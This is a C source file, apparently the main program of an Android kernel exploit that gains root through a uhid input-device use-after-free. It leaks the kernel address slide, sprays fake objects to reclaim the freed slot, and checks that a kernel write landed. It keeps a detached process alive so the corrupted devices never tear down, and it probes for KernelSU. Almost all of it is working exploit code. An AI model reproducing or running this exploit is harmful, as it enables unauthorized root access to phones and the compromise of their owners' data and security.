#define _GNU_SOURCE
#include "anchor.h"
#include "cmd_chain.h"
#include "common.h"
#include "fake.h"
#include "ksu.h"
#include "pair.h"
#include "spray.h"
#include "uhid.h"
#include "util.h"

#include <sched.h>
#include <signal.h>

int koz_pin(int cpu) {
    cpu_set_t set;

    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}

/* Park a process so the uhid/input devices created by the chain stay alive:
 * their teardown would walk input_dev state the chain already freed and
 * replaced, which is the one path that can still take the kernel down.
 *
 * The parked process must not inherit any of our stdio.  It inherits the
 * shell's stdin (the ADB channel pipe/pty) and keeps it open forever, and an
 * open grandchild fd is enough for the host side to never see the end of the
 * command: the app then sat on stage 2 with the root already live.  Detach
 * first, then sleep; the uhid fds are inherited as before.  A failed fork()
 * parks in place instead of returning, because returning there would close
 * the devices. */
void koz_park(void) {
    pid_t p = fork();

    if (p == 0 || p < 0) {
        int fd;

        if (p < 0)
            KOZ_LOG("[!] park fork failed; keeping this process alive");
        fd = open("/dev/null", O_RDWR);
        if (fd >= 0) {
            (void)dup2(fd, 0);
            (void)dup2(fd, 1);
            (void)dup2(fd, 2);
            if (fd > 2)
                close(fd);
        }
        (void)setsid();
        for (;;)
            pause();
    }
}

static int cmd_leak(void) {
    struct koz_anchor host;
    unsigned long long slide = 0, base = 0;

    if (koz_leak_slide(&slide) < 0) {
        KOZ_LOG("[-] slide leak failed");
        return 1;
    }
    KOZ_LOG("[+] slide=%#llx", slide);
    if (koz_leak_host(&host, &base) < 0) {
        KOZ_LOG("[-] host anchor calibration failed");
        return 1;
    }
    KOZ_LOG("[+] anchor base=%#llx node=%s", base, host.node);
    koz_anchor_close(&host);
    return 0;
}

/* Direct-store probe: the reclaimed input_dev admits only EV_SYN, so the
 * pad's switch event is dropped and input_sync() stores eight zero bytes
 * at uhid_device.running.  The anchor then rejects further INPUT2 with
 * -EINVAL, which proves the reclaim and the store without any indirect
 * call. */
static int cmd_direct(void) {
    struct koz_anchor host;
    unsigned long long slide = 0, base = 0;
    unsigned char payload[KOZ_SPRAY_LEN];
    static const uint8_t mute[2] = { 0x02, 0x02 };
    int pad = -1, writable;

    if (koz_pin(0) != 0) {
        KOZ_LOG("[-] pin cpu0 failed");
        return 1;
    }
    if (koz_spray_setup() < 0) {
        KOZ_LOG("[-] spray setup failed");
        return 1;
    }
    if (koz_leak_slide(&slide) < 0) {
        KOZ_LOG("[-] slide leak failed");
        return 1;
    }
    KOZ_LOG("[+] slide=%#llx", slide);
    if (koz_leak_host(&host, &base) < 0) {
        KOZ_LOG("[-] host anchor calibration failed");
        return 1;
    }
    KOZ_LOG("[+] anchor base=%#llx node=%s", base, host.node);

    if (!koz_anchor_writable(&host)) {
        KOZ_LOG("[-] anchor is not writable before the fire");
        koz_anchor_close(&host);
        return 1;
    }
    if (koz_pair_uaf(&pad) < 0) {
        KOZ_LOG("[-] pair/uaf failed");
        koz_anchor_close(&host);
        return 1;
    }

    /* First thing after the free: reclaim the slot. */
    koz_fake_direct(payload, sizeof(payload), base + 40);
    if (koz_spray_put(KOZ_SPRAY_COUNT, payload, sizeof(payload)) < 0) {
        KOZ_LOG("[-] spray failed");
        return 1;
    }
    usleep(20000);
    if (koz_uhid_input2(pad, mute, sizeof(mute)) < 0)
        KOZ_LOG("[!] pad trigger write failed");
    usleep(50000);
    KOZ_LOG("[+] touch side freed; direct payload fired");

    writable = koz_anchor_writable(&host);
    if (writable)
        KOZ_LOG("[-] direct store missed (anchor running still 1)");
    else
        KOZ_LOG("[+] direct store landed (anchor running == 0)");

    koz_park();
    return writable ? 2 : 0;
}

/* Manager probe: KMI derivation and ksud discovery, no root needed. */
static int cmd_ksu(const char *manager) {
    char lib[700], kmi[64];

    if (koz_ksu_kmi(kmi, sizeof(kmi)) < 0) {
        KOZ_LOG("[-] kmi derive failed");
        return 1;
    }
    KOZ_LOG("[+] kmi=%s", kmi);
    if (koz_ksu_locate(manager, lib, sizeof(lib)) < 0) {
        KOZ_LOG("[-] ksud not found for %s", manager);
        return 1;
    }
    KOZ_LOG("[+] ksud=%s", lib);
    KOZ_LOG("[+] module_live=%d", koz_ksu_module_live());
    return 0;
}

int main(int argc, char **argv) {
    const char *mode = argc > 1 ? argv[1] : "leak";
    const char *manager = argc > 2 ? argv[2] : KOZ_KSU_MANAGER;

    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    KOZ_LOG("[koz] build %s", KOZ_BUILD);
    KOZ_LOG("[koz] target %s", KOZ_TARGET_RELEASE);

    if (!strcmp(mode, "leak"))
        return cmd_leak();
    if (!strcmp(mode, "direct"))
        return cmd_direct();
    if (!strcmp(mode, "chain"))
        return koz_cmd_chain(manager);
    if (!strcmp(mode, "ksu"))
        return cmd_ksu(manager);

    KOZ_LOG("usage: %s leak|direct|chain|ksu [manager]", argv[0]);
    return 2;
}
